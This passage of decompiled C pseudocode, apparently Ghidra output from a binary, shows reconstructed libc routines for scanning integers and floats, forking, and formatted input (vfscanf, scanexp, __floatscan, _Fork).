            if (pbVar13 != pbVar8) break;
            iVar11 = __shgetc(param_1);
            if (param_2 <= (byte)puVar17[iVar11]) goto LAB_00053288;
            pbVar8 = *(byte **)(param_1 + 0x68);
          }
          *(byte **)(param_1 + 4) = pbVar13 + 1;
        } while ((byte)puVar17[*pbVar13] < param_2);
LAB_00053288:
        piVar10 = __errno_location();
        *piVar10 = 0x22;
        if ((param_6 & 1) == 0) {
          uVar4 = uVar6;
          if (-1 < *(int *)(param_1 + 0x70)) goto LAB_000532c4;
          if (uVar15 != 0) {
            uVar15 = 0xffffffff;
            goto LAB_000532e0;
          }
          goto LAB_00053684;
        }
        uVar15 = 0;
        uVar4 = CONCAT44(param_5,param_6);
        if (-1 < *(int *)(param_1 + 0x70)) {
LAB_000532c4:
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
          goto LAB_000532d8;
        }
        goto LAB_000532e0;
      }
    }
LAB_00052f6c:
    if (-1 < *(int *)(param_1 + 0x70)) {
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
    }
    __shlim(param_1);
  }
  param_6 = 0;
  piVar10 = __errno_location();
  *piVar10 = 0x16;
  param_5 = 0;
LAB_00052fc4:
  return CONCAT44(param_5,param_6);
LAB_00053780:
  uVar16 = uVar14 + uVar18;
  if (~uVar18 < uVar14) {
LAB_00053610:
    param_2 = 10;
    uVar4 = uVar5;
    if ((byte)puVar17[uVar12] < 10) goto LAB_0005324c;
    goto LAB_00053334;
  }
  goto LAB_00053574;
}

// ---- _Fork @ 000544fc ----

void _Fork(void)

{
  char cVar1;
  undefined *puVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  undefined4 in_HW_ULR;
  undefined1 auStack_90 [128];
  
  __block_all_sigs(auStack_90);
  dummy(0xffffffff);
  __lock(PTR___abort_lock_000907e4);
  iVar3 = __syscall0(0xfa2);
  if (iVar3 == 0) {
    iVar5 = getHWRegister(in_HW_ULR);
    uVar4 = __syscall0(0x107e);
    *(undefined4 *)(iVar5 + -0x7060) = uVar4;
    puVar2 = PTR___thread_list_lock_000908ac;
    *(undefined4 *)(iVar5 + -0x7024) = 0;
    *(undefined4 *)puVar2 = 0;
    puVar2 = PTR___libc_00090698;
    *(undefined4 *)(iVar5 + -0x7028) = 0;
    cVar1 = puVar2[3];
    *(int *)(iVar5 + -0x706c) = iVar5 + -0x7070;
    *(int *)(iVar5 + -0x7068) = iVar5 + -0x7070;
    *(undefined4 *)(puVar2 + 4) = 0;
    if (cVar1 != '\0') {
      puVar2[3] = 0xff;
    }
  }
  __unlock(PTR___abort_lock_000907e4);
  dummy(iVar3 == 0);
  __restore_sigs(auStack_90);
  __syscall_ret(iVar3);
  return;
}

// ---- vfscanf @ 000559ac ----

int vfscanf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  undefined *puVar1;
  undefined *puVar2;
  code *pcVar3;
  int iVar4;
  byte *pbVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  void *unaff_s2;
  void *unaff_s3;
  uint uVar13;
  double *pdVar14;
  double dVar15;
  int *local_res8;
  int local_68;
  int local_64;
  byte *local_60;
  int local_50;
  
  local_50 = 0;
  if (-1 < *(int *)&__s->field_0x4c) {
    local_50 = __lockfile();
  }
  if (__s->_IO_read_ptr == (char *)0x0) {
    __toread(__s);
    local_68 = -1;
    if (__s->_IO_read_ptr == (char *)0x0) goto LAB_00055b8c;
  }
  puVar1 = PTR_DAT_0008ffd0;
  local_60 = (byte *)0x0;
  pcVar3 = (code *)(PTR_LAB_0009076c + 0x58dc);
  local_68 = 0;
  uVar13 = 0;
  local_res8 = (int *)__arg;
  while (uVar12 = (uint)(byte)*__format, uVar12 != 0) {
    iVar4 = (*pcVar3)(uVar12);
    pbVar5 = (byte *)__format;
    if (iVar4 == 0) {
      if ((uVar12 != 0x25) || (uVar12 = (uint)((byte *)__format)[1], uVar12 == 0x25)) {
        __shlim(__s);
        if (*__format == 0x25) {
          __format = (char *)((byte *)__format + 1);
          do {
            pbVar5 = (byte *)__s->_IO_read_ptr;
            if (pbVar5 == (byte *)__s->__pad5) {
              uVar12 = __shgetc(__s);
            }
            else {
              __s->_IO_read_ptr = (char *)(pbVar5 + 1);
              uVar12 = (uint)*pbVar5;
            }
            iVar4 = (*pcVar3)(uVar12);
          } while (iVar4 != 0);
        }
        else {
          pbVar5 = (byte *)__s->_IO_read_ptr;
          if (pbVar5 == (byte *)__s->__pad5) {
            uVar12 = __shgetc(__s);
          }
          else {
            __s->_IO_read_ptr = (char *)(pbVar5 + 1);
            uVar12 = (uint)*pbVar5;
          }
        }
        if ((byte)*__format == uVar12) {
          uVar12 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
          uVar7 = uVar12 + *(int *)(__s->_unused2 + 0xc);
          uVar8 = uVar13 + uVar7;
          local_60 = local_60 +
                     (uint)(uVar8 < uVar13) +
                     (uint)(uVar7 < uVar12) + ((int)uVar12 >> 0x1f) + *(int *)(__s->_unused2 + 8);
          goto LAB_00055b78;
        }
        if (-1 < *(int *)__s->_unused2) {
          __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
        }
        if (((int)uVar12 < 0) && (local_68 == 0)) {
          local_68 = -1;
        }
        break;
      }
      pbVar5 = (byte *)__format + 2;
      if (uVar12 == 0x2a) {
        pdVar14 = (double *)0x0;
      }
      else if ((uVar12 - 0x30 < 10) && (((byte *)__format)[2] == 0x24)) {
        pdVar14 = (double *)arg_n(local_res8);
        pbVar5 = (byte *)__format + 3;
      }
      else {
        pbVar5 = (byte *)__format + 1;
        pdVar14 = (double *)*local_res8;
        local_res8 = local_res8 + 1;
      }
      local_64 = 0;
      while( true ) {
        uVar12 = (uint)*pbVar5;
        pbVar11 = pbVar5 + 1;
        if (9 < uVar12 - 0x30) break;
        local_64 = local_64 * 10 + uVar12 + -0x30;
        pbVar5 = pbVar11;
      }
      if (uVar12 == 0x6d) {
        unaff_s3 = (void *)0x0;
        unaff_s2 = (void *)0x0;
        pbVar5 = pbVar11;
      }
      uVar8 = (uint)*pbVar5;
      __format = (char *)(pbVar5 + 1);
      if (uVar8 < 0x6b) {
        if (0x52 < uVar8) {
          pbVar11 = (byte *)0x5f4121;
          if ((1 << (uVar8 - 0x53 & 0x1f) & 0x5f4121U) != 0) goto LAB_00055dfc;
          if (uVar8 == 0x6a) {
LAB_00056070:
            iVar4 = 3;
          }
          else {
            if (uVar8 != 0x68) goto LAB_00056010;
            iVar4 = -1;
            if (pbVar5[1] == 0x68) {
              __format = (char *)(pbVar5 + 2);
              iVar4 = -2;
            }
          }
          goto LAB_00055ed0;
        }
        iVar4 = 2;
        if (uVar8 == 0x4c) goto LAB_00055ed0;
        if (0x4c < uVar8) goto LAB_00056010;
        if (uVar8 == 0x43) {
LAB_00055dfc:
          iVar4 = 0;
          __format = (char *)pbVar5;
          goto LAB_00055ed0;
        }
        if (uVar8 < 0x44) {
          if (uVar8 == 0x41) goto LAB_00055dfc;
        }
        else if (uVar8 - 0x45 < 3) goto LAB_00055dfc;
LAB_00056010:
        if (local_68 == 0) {
          local_68 = -1;
        }
LAB_000563f8:
        if (uVar12 == 0x6d && pdVar14 != (double *)0x0) {
          free(unaff_s2);
          free(unaff_s3);
        }
        break;
      }
      if (0xe < (uVar8 - 0x6c & 0xff)) goto LAB_00056010;
      uVar8 = 1 << (uVar8 - 0x6c & 0x1f);
      if ((uVar8 & 0x129c) != 0) goto LAB_00055dfc;
      if ((uVar8 & 0x4100) == 0) {
        if ((uVar8 & 1) == 0) goto LAB_00056010;
        iVar4 = 1;
        if (pbVar5[1] == 0x6c) {
          __format = (char *)(pbVar5 + 2);
          goto LAB_00056070;
        }
      }
      else {
        iVar4 = 1;
      }
LAB_00055ed0:
      uVar8 = (uint)(byte)*__format;
      if ((uVar8 & 0x2f) == 3) {
        uVar8 = uVar8 | 0x20;
        iVar4 = 1;
      }
      if (uVar8 == 99) {
        if (local_64 < 1) {
          local_64 = 1;
        }
LAB_00055f08:
        __shlim(__s,pbVar11,local_64 >> 0x1f,local_64);
        if (__s->_IO_read_ptr == (char *)__s->__pad5) {
          iVar6 = __shgetc(__s);
          if (iVar6 < 0) goto LAB_00056010;
        }
        else {
          __s->_IO_read_ptr = __s->_IO_read_ptr + 1;
        }
        if (-1 < *(int *)__s->_unused2) {
          __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
        }
        if (uVar8 < 0x79) {
          if (uVar8 < 0x58) {
            if ((uVar8 == 0x41) || (uVar8 - 0x45 < 3)) {
              dVar15 = (double)__floatscan(__s,iVar4,0);
              uVar8 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
              uVar7 = uVar8 + *(int *)(__s->_unused2 + 0xc);
              if ((uint)(uVar7 < uVar8) + ((int)uVar8 >> 0x1f) + *(int *)(__s->_unused2 + 8) == 0 &&
                  uVar7 == 0) goto LAB_000563f8;
              if (pdVar14 != (double *)0x0) {
                if ((iVar4 == 1) || (iVar4 == 2)) {
                  *pdVar14 = dVar15;
                }
                else if (iVar4 == 0) {
                  *(float *)pdVar14 = (float)dVar15;
                }
              }
            }
          }
          else if (uVar8 - 0x58 < 0x21) {
            iVar4 = (*(code *)(self_path + *(int *)(puVar1 + (uVar8 - 0x58) * 4 + -0x21c8) + 0xbe8))
                              ();
            return iVar4;
          }
        }
        uVar12 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
        uVar7 = uVar12 + *(int *)(__s->_unused2 + 0xc);
        uVar8 = uVar13 + uVar7;
        local_60 = local_60 +
                   (uint)(uVar8 < uVar13) +
                   (uint)(uVar7 < uVar12) + ((int)uVar12 >> 0x1f) + *(int *)(__s->_unused2 + 8);
        if (pdVar14 != (double *)0x0) {
          local_68 = local_68 + 1;
        }
        goto LAB_00055b78;
      }
      if (uVar8 != 0x6e) {
        if (uVar8 != 0x5b) {
          __shlim(__s,pbVar11,0,0);
          puVar2 = PTR___shgetc_00090924;
          do {
            pbVar5 = (byte *)__s->_IO_read_ptr;
            if (pbVar5 == (byte *)__s->__pad5) {
              uVar7 = (*(code *)puVar2)(__s);
            }
            else {
              __s->_IO_read_ptr = (char *)(pbVar5 + 1);
              uVar7 = (uint)*pbVar5;
            }
            iVar6 = (*pcVar3)(uVar7);
          } while (iVar6 != 0);
          if (-1 < *(int *)__s->_unused2) {
            __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
          }
          pbVar11 = *(byte **)(__s->_unused2 + 8);
          uVar7 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
          uVar9 = uVar7 + *(int *)(__s->_unused2 + 0xc);
          uVar10 = uVar13 + uVar9;
          local_60 = pbVar11 + (uint)(uVar9 < uVar7) + ((int)uVar7 >> 0x1f) +
                     (int)(local_60 + (uVar10 < uVar13));
          uVar13 = uVar10;
        }
        goto LAB_00055f08;
      }
      store_int(pdVar14,iVar4,local_60,uVar13);
      __format = (char *)((byte *)__format + 1);
    }
    else {
      do {
        __format = (char *)pbVar5;
        iVar4 = (*pcVar3)(((byte *)__format)[1]);
        pbVar5 = (byte *)__format + 1;
      } while (iVar4 != 0);
      __shlim(__s);
      do {
        pbVar5 = (byte *)__s->_IO_read_ptr;
        if (pbVar5 == (byte *)__s->__pad5) {
          uVar12 = __shgetc(__s);
        }
        else {
          __s->_IO_read_ptr = (char *)(pbVar5 + 1);
          uVar12 = (uint)*pbVar5;
        }
        iVar4 = (*pcVar3)(uVar12);
      } while (iVar4 != 0);
      if (-1 < *(int *)__s->_unused2) {
        __s->_IO_read_ptr = __s->_IO_read_ptr + -1;
      }
      uVar12 = (int)__s->_IO_read_ptr - (int)__s->_IO_save_end;
      uVar7 = uVar12 + *(int *)(__s->_unused2 + 0xc);
      uVar8 = uVar13 + uVar7;
      local_60 = local_60 +
                 (uint)(uVar8 < uVar13) +
                 (uint)(uVar7 < uVar12) + ((int)uVar12 >> 0x1f) + *(int *)(__s->_unused2 + 8);
LAB_00055b78:
      __format = (char *)((byte *)__format + 1);
      uVar13 = uVar8;
    }
  }
LAB_00055b8c:
  if (local_50 != 0) {
    __unlockfile(__s);
  }
  return local_68;
}

// ---- scanexp @ 00057e3c ----

undefined8 scanexp(int param_1,int param_2)

{
  bool bVar1;
  uint uVar2;
  byte *pbVar3;
  uint uVar4;
  uint uVar5;
  byte *pbVar6;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  uint uVar12;
  
  pbVar3 = *(byte **)(param_1 + 4);
  if (pbVar3 == *(byte **)(param_1 + 0x68)) {
    uVar12 = __shgetc();
  }
  else {
    *(byte **)(param_1 + 4) = pbVar3 + 1;
    uVar12 = (uint)*pbVar3;
  }
  if ((uVar12 == 0x2b) || (uVar12 == 0x2d)) {
    pbVar3 = *(byte **)(param_1 + 4);
    if (pbVar3 == *(byte **)(param_1 + 0x68)) {
      uVar4 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar3 + 1;
      uVar4 = (uint)*pbVar3;
    }
    if (uVar4 - 0x30 < 10) {
      bVar1 = uVar12 == 0x2d;
      goto LAB_00057eb8;
    }
    iVar11 = *(int *)(param_1 + 0x70);
    if (param_2 == 0) goto LAB_000581a8;
    if (iVar11 < 0) goto LAB_00058194;
    iVar11 = *(int *)(param_1 + 4);
    *(int *)(param_1 + 4) = iVar11 + -1;
    iVar11 = iVar11 + -2;
  }
  else {
    bVar1 = false;
    uVar4 = uVar12;
    if (uVar12 - 0x30 < 10) {
LAB_00057eb8:
      uVar12 = 0;
      do {
        pbVar3 = *(byte **)(param_1 + 4);
        uVar12 = (uVar12 * 10 + uVar4) - 0x30;
        iVar11 = (int)uVar12 >> 0x1f;
        if (pbVar3 == *(byte **)(param_1 + 0x68)) {
          uVar4 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar3 + 1;
          uVar4 = (uint)*pbVar3;
        }
        if (9 < uVar4 - 0x30) goto LAB_00057f3c;
      } while ((int)uVar12 < 0xccccccc);
      do {
        uVar5 = uVar12 >> 0x1e;
        uVar8 = uVar12 * 4;
        uVar2 = uVar12 * 5;
        uVar9 = uVar12 * 10;
        uVar10 = uVar9 + uVar4;
        uVar12 = uVar10 - 0x30;
        pbVar3 = *(byte **)(param_1 + 4);
        iVar11 = (uint)(uVar12 < uVar10) +
                 (uint)(uVar10 < uVar9) +
                 (uVar2 >> 0x1f | ((uint)(uVar2 < uVar8) + (uVar5 | iVar11 << 2) + iVar11) * 2) +
                 ((int)uVar4 >> 0x1f) + -1;
        if (pbVar3 == *(byte **)(param_1 + 0x68)) {
          uVar4 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar3 + 1;
          uVar4 = (uint)*pbVar3;
        }
        if (9 < uVar4 - 0x30) goto LAB_00057f3c;
      } while ((iVar11 < 0x147ae15) && ((iVar11 != 0x147ae14 || (uVar12 < 0x7ae147ae))));
      pbVar3 = *(byte **)(param_1 + 0x68);
      while( true ) {
        pbVar6 = *(byte **)(param_1 + 4);
        while (pbVar6 != pbVar3) {
          *(byte **)(param_1 + 4) = pbVar6 + 1;
          if (9 < *pbVar6 - 0x30) goto LAB_00057f3c;
          pbVar6 = *(byte **)(param_1 + 4);
        }
        iVar7 = __shgetc(param_1);
        if (9 < iVar7 - 0x30U) break;
        pbVar3 = *(byte **)(param_1 + 0x68);
      }
LAB_00057f3c:
      if (-1 < *(int *)(param_1 + 0x70)) {
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      }
      if (bVar1) {
        iVar11 = -(uint)(uVar12 != 0) - iVar11;
        uVar12 = -uVar12;
      }
      goto LAB_00057f70;
    }
    iVar11 = *(int *)(param_1 + 0x70);
LAB_000581a8:
    if (iVar11 < 0) {
LAB_00058194:
      iVar11 = -0x80000000;
      uVar12 = 0;
      goto LAB_00057f70;
    }
    iVar11 = *(int *)(param_1 + 4) + -1;
  }
  *(int *)(param_1 + 4) = iVar11;
  iVar11 = -0x80000000;
  uVar12 = 0;
LAB_00057f70:
  return CONCAT44(iVar11,uVar12);
}

// ---- __floatscan @ 00059314 ----

double __floatscan(int param_1,uint param_2,int param_3)

{
  bool bVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  undefined *puVar5;
  undefined *puVar6;
  byte *pbVar7;
  int *piVar8;
  char *pcVar9;
  uint uVar10;
  int iVar11;
  byte *pbVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  uint uVar23;
  double dVar24;
  double dVar25;
  double dVar26;
  undefined4 uVar27;
  undefined4 uVar28;
  double dVar29;
  longlong lVar30;
  
  if (2 < param_2) {
    return 0.0;
  }
  iVar19 = *(int *)(PTR_DAT_0008ffd0 + param_2 * 4 + -0x2124);
  uVar18 = *(uint *)(PTR_DAT_0008ffd0 + param_2 * 4 + -0x2118);
  do {
    pbVar7 = *(byte **)(param_1 + 4);
    if (pbVar7 == *(byte **)(param_1 + 0x68)) {
      uVar14 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar14 = (uint)*pbVar7;
    }
  } while ((uVar14 == 0x20) || (uVar14 - 9 < 5));
  if (uVar14 == 0x2b) {
    iVar20 = 1;
    dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20c0);
LAB_000595f8:
    pbVar7 = *(byte **)(param_1 + 4);
    if (pbVar7 == *(byte **)(param_1 + 0x68)) {
      uVar14 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar14 = (uint)*pbVar7;
    }
  }
  else {
    if (uVar14 == 0x2d) {
      dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20c8);
      iVar20 = -1;
      goto LAB_000595f8;
    }
    iVar20 = 1;
    dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20c0);
  }
  if ((uVar14 | 0x20) != 0x69) {
    if ((uVar14 | 0x20) != 0x6e) {
      if (uVar14 == 0x30) {
        pbVar7 = *(byte **)(param_1 + 4);
        if (pbVar7 == *(byte **)(param_1 + 0x68)) {
          uVar10 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar7 + 1;
          uVar10 = (uint)*pbVar7;
        }
        if ((uVar10 | 0x20) == 0x78) {
          pbVar7 = *(byte **)(param_1 + 4);
          if (pbVar7 == *(byte **)(param_1 + 0x68)) {
            uVar14 = __shgetc(param_1,0x30);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar7 + 1;
            uVar14 = (uint)*pbVar7;
          }
          bVar1 = false;
          if (uVar14 == 0x30) {
            pbVar7 = *(byte **)(param_1 + 0x68);
            do {
              while( true ) {
                pbVar12 = *(byte **)(param_1 + 4);
                if (pbVar12 != pbVar7) break;
                uVar14 = __shgetc(param_1);
                if (uVar14 != 0x30) goto LAB_00059bb0;
                pbVar7 = *(byte **)(param_1 + 0x68);
              }
              *(byte **)(param_1 + 4) = pbVar12 + 1;
              uVar14 = (uint)*pbVar12;
            } while (uVar14 == 0x30);
LAB_00059bb0:
            bVar1 = true;
          }
          iVar11 = 0;
          if (uVar14 == 0x2e) {
            pbVar7 = *(byte **)(param_1 + 4);
            if (pbVar7 == *(byte **)(param_1 + 0x68)) {
              uVar14 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar7 + 1;
              uVar14 = (uint)*pbVar7;
            }
            if (uVar14 == 0x30) {
              pbVar7 = *(byte **)(param_1 + 0x68);
              iVar11 = 0;
              iVar15 = 0;
              do {
                while( true ) {
                  iVar21 = iVar15;
                  pbVar12 = *(byte **)(param_1 + 4);
                  if (pbVar12 != pbVar7) break;
                  uVar14 = __shgetc(param_1);
                  iVar11 = iVar11 - (uint)(iVar21 == 0);
                  if (uVar14 != 0x30) goto LAB_0005a1e8;
                  pbVar7 = *(byte **)(param_1 + 0x68);
                  iVar15 = iVar21 + -1;
                }
                *(byte **)(param_1 + 4) = pbVar12 + 1;
                uVar14 = (uint)*pbVar12;
                iVar11 = iVar11 - (uint)(iVar21 == 0);
                iVar15 = iVar21 + -1;
              } while (uVar14 == 0x30);
LAB_0005a1e8:
              uVar10 = iVar21 - 1;
              bVar1 = true;
              bVar2 = true;
            }
            else {
              iVar11 = 0;
              uVar10 = 0;
              bVar2 = true;
            }
          }
          else {
            uVar10 = 0;
            bVar2 = false;
          }
          puVar6 = PTR___shgetc_00090924;
          puVar5 = PTR_DAT_0008ffd0;
          dVar29 = *(double *)(PTR_DAT_0008ffd0 + -0x2c08);
          dVar24 = 0.0;
          uVar28 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x2c0c);
          iVar15 = 0;
          uVar27 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x2c10);
          uVar23 = 0;
          bVar4 = false;
          dVar26 = *(double *)(PTR_DAT_0008ffd0 + -0x20b0);
          uVar22 = 0;
LAB_00059c14:
          uVar17 = uVar14 - 0x30;
          if (uVar17 < 10) goto LAB_00059c80;
LAB_00059c20:
          uVar13 = uVar14 | 0x20;
          if (uVar13 - 0x61 < 6) goto LAB_00059c80;
          uVar16 = uVar10;
          iVar21 = iVar11;
          if (uVar14 == 0x2e) goto LAB_00059c3c;
          if (bVar1) {
            if (!bVar2) {
              uVar16 = uVar23;
              iVar21 = iVar15;
            }
            if (iVar15 < 1) {
              uVar10 = uVar23 + 1;
              if (iVar15 != 0) goto LAB_00059d94;
              bVar1 = uVar10 < uVar23;
              uVar14 = uVar22;
              if (7 < uVar23) goto LAB_00059e24;
              goto LAB_00059d98;
            }
            goto LAB_00059e24;
          }
          if (*(int *)(param_1 + 0x70) < 0) goto LAB_0005a2b4;
          iVar19 = *(int *)(param_1 + 4);
          if (param_3 == 0) goto LAB_0005a118;
          if (!bVar2) {
            *(int *)(param_1 + 4) = iVar19 + -2;
            goto LAB_0005a134;
          }
          goto LAB_0005a228;
        }
        if (-1 < *(int *)(param_1 + 0x70)) {
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        }
      }
      dVar24 = (double)decfloat(param_1,uVar14,uVar18,iVar19,iVar20,param_3);
      return dVar24;
    }
    pbVar7 = *(byte **)(param_1 + 4);
    if (*(byte **)(param_1 + 0x68) == pbVar7) {
      uVar18 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar18 = (uint)*pbVar7;
    }
    if ((uVar18 | 0x20) == 0x61) {
      pbVar7 = *(byte **)(param_1 + 4);
      if (*(byte **)(param_1 + 0x68) == pbVar7) {
        uVar18 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar7 + 1;
        uVar18 = (uint)*pbVar7;
      }
      if ((uVar18 | 0x20) == 0x6e) {
        pcVar9 = *(char **)(param_1 + 4);
        if (*(char **)(param_1 + 0x68) == pcVar9) {
          iVar19 = __shgetc(param_1);
          bVar1 = iVar19 != 0x28;
        }
        else {
          *(char **)(param_1 + 4) = pcVar9 + 1;
          bVar1 = *pcVar9 != '(';
        }
        iVar19 = 1;
        if (bVar1) {
          if (-1 < *(int *)(param_1 + 0x70)) {
            dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20b8);
            *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            return dVar24;
          }
LAB_000597d0:
          return *(double *)(PTR_DAT_0008ffd0 + -0x20b8);
        }
        while( true ) {
          pbVar7 = *(byte **)(param_1 + 4);
          if (pbVar7 == *(byte **)(param_1 + 0x68)) {
            uVar18 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar7 + 1;
            uVar18 = (uint)*pbVar7;
          }
          if (((9 < uVar18 - 0x30) && (0x19 < (uVar18 & 0xffffffdf) - 0x41)) && (uVar18 != 0x5f))
          break;
          iVar19 = iVar19 + 1;
        }
        if (uVar18 == 0x29) goto LAB_000597d0;
        if (-1 < *(int *)(param_1 + 0x70)) {
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        }
        if (param_3 != 0) {
          if ((iVar19 != 0) && (-1 < *(int *)(param_1 + 0x70))) {
            iVar11 = *(int *)(param_1 + 4) + -1;
            iVar20 = iVar11;
            do {
              iVar15 = iVar20;
              iVar20 = iVar15 + -1;
            } while (iVar20 != iVar11 - iVar19);
            *(int *)(param_1 + 4) = iVar15;
          }
          goto LAB_000597d0;
        }
        goto LAB_0005963c;
      }
    }
    goto LAB_0005961c;
  }
  pbVar7 = *(byte **)(param_1 + 4);
  if (pbVar7 == *(byte **)(param_1 + 0x68)) {
    uVar18 = __shgetc(param_1);
  }
  else {
    *(byte **)(param_1 + 4) = pbVar7 + 1;
    uVar18 = (uint)*pbVar7;
  }
  if ((uVar18 | 0x20) == 0x6e) {
    pbVar7 = *(byte **)(param_1 + 4);
    if (*(byte **)(param_1 + 0x68) == pbVar7) {
      uVar18 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar18 = (uint)*pbVar7;
    }
    if ((uVar18 | 0x20) == 0x66) {
      pbVar7 = *(byte **)(param_1 + 4);
      if (pbVar7 == *(byte **)(param_1 + 0x68)) {
        uVar18 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar7 + 1;
        uVar18 = (uint)*pbVar7;
      }
      if ((uVar18 | 0x20) == 0x69) {
        pbVar7 = *(byte **)(param_1 + 4);
        if (pbVar7 == *(byte **)(param_1 + 0x68)) {
          uVar18 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar7 + 1;
          uVar18 = (uint)*pbVar7;
        }
        if ((uVar18 | 0x20) == 0x6e) {
          pbVar7 = *(byte **)(param_1 + 4);
          if (pbVar7 == *(byte **)(param_1 + 0x68)) {
            uVar18 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar7 + 1;
            uVar18 = (uint)*pbVar7;
          }
          if ((uVar18 | 0x20) == 0x69) {
            pbVar7 = *(byte **)(param_1 + 4);
            if (pbVar7 == *(byte **)(param_1 + 0x68)) {
              uVar18 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar7 + 1;
              uVar18 = (uint)*pbVar7;
            }
            if ((uVar18 | 0x20) != 0x74) {
              if (param_3 == 0) goto LAB_0005961c;
              iVar19 = *(int *)(param_1 + 0x70);
              if (iVar19 < 0) {
                return dVar24;
              }
              iVar20 = 6;
              goto LAB_00059a84;
            }
            pbVar7 = *(byte **)(param_1 + 4);
            if (pbVar7 == *(byte **)(param_1 + 0x68)) {
              uVar18 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar7 + 1;
              uVar18 = (uint)*pbVar7;
            }
            if ((uVar18 | 0x20) == 0x79) {
              return dVar24;
            }
            iVar20 = 7;
          }
          else {
            iVar20 = 5;
          }
        }
        else {
          iVar20 = 4;
        }
        if (param_3 == 0) goto LAB_0005961c;
        iVar19 = *(int *)(param_1 + 0x70);
        if (iVar19 < 0) {
          return dVar24;
        }
      }
      else {
        iVar19 = *(int *)(param_1 + 0x70);
        if (iVar19 < 0) {
          return dVar24;
        }
        iVar20 = 3;
      }
LAB_00059a84:
      iVar11 = *(int *)(param_1 + 4);
      *(int *)(param_1 + 4) = iVar11 + -1;
      if (param_3 == 0) {
        return dVar24;
      }
      if (iVar20 == 3) {
        return dVar24;
      }
      if (iVar19 < 0) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -2;
      if (iVar20 == 4) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -3;
      if (iVar20 == 5) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -4;
      if (iVar20 == 6) {
        return dVar24;
      }
      *(int *)(param_1 + 4) = iVar11 + -5;
      return dVar24;
    }
  }
LAB_0005961c:
  if (-1 < *(int *)(param_1 + 0x70)) {
    *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
  }
LAB_0005963c:
  piVar8 = __errno_location();
  *piVar8 = 0x16;
  __shlim(param_1);
  return 0.0;
  while( true ) {
    dVar24 = dVar24 + dVar24;
    iVar11 = iVar11 - (uint)(uVar14 == 0);
    uVar10 = uVar14 - 1;
    if ((int)uVar22 < 0) break;
LAB_00059ef4:
    uVar14 = uVar10;
    uVar22 = uVar22 * 2;
    if (*(double *)(PTR_DAT_0008ffd0 + -0x2c10) <= dVar24) {
      uVar22 = uVar22 + 1;
      dVar24 = dVar24 + (dVar24 - *(double *)(puVar5 + -0x2c08));
      iVar11 = iVar11 - (uint)(uVar14 == 0);
      uVar10 = uVar14 - 1;
      if ((int)uVar22 < 0) {
        uVar14 = uVar14 + 0x1f;
        goto LAB_00059f20;
      }
      goto LAB_00059ef4;
    }
  }
  uVar14 = uVar14 + 0x1f;
LAB_00059f20:
  uVar23 = uVar14 - iVar19;
  iVar11 = (((uint)(uVar14 < uVar10) + iVar11) - (iVar19 >> 0x1f)) - (uint)(uVar14 < uVar23);
  if (((iVar11 < (int)uVar18 >> 0x1f) ||
      ((uVar23 = (uint)(uVar23 < uVar18), (int)uVar18 >> 0x1f == iVar11 && (uVar23 != 0)))) &&
     (uVar18 = (uVar10 - iVar19) + 0x20, (int)uVar18 < 0)) {
    dVar29 = scalbn(*(double *)(puVar5 + -0x2c08),uVar23);
    dVar26 = (double)iVar20;
    dVar29 = (double)copysignl(dVar29,dVar26);
  }
  else {
    if (0x34 < (int)uVar18) {
      dVar29 = 0.0;
      dVar26 = (double)iVar20;
      goto LAB_00059ffc;
    }
    dVar29 = scalbn(*(double *)(puVar5 + -0x2c08),uVar23);
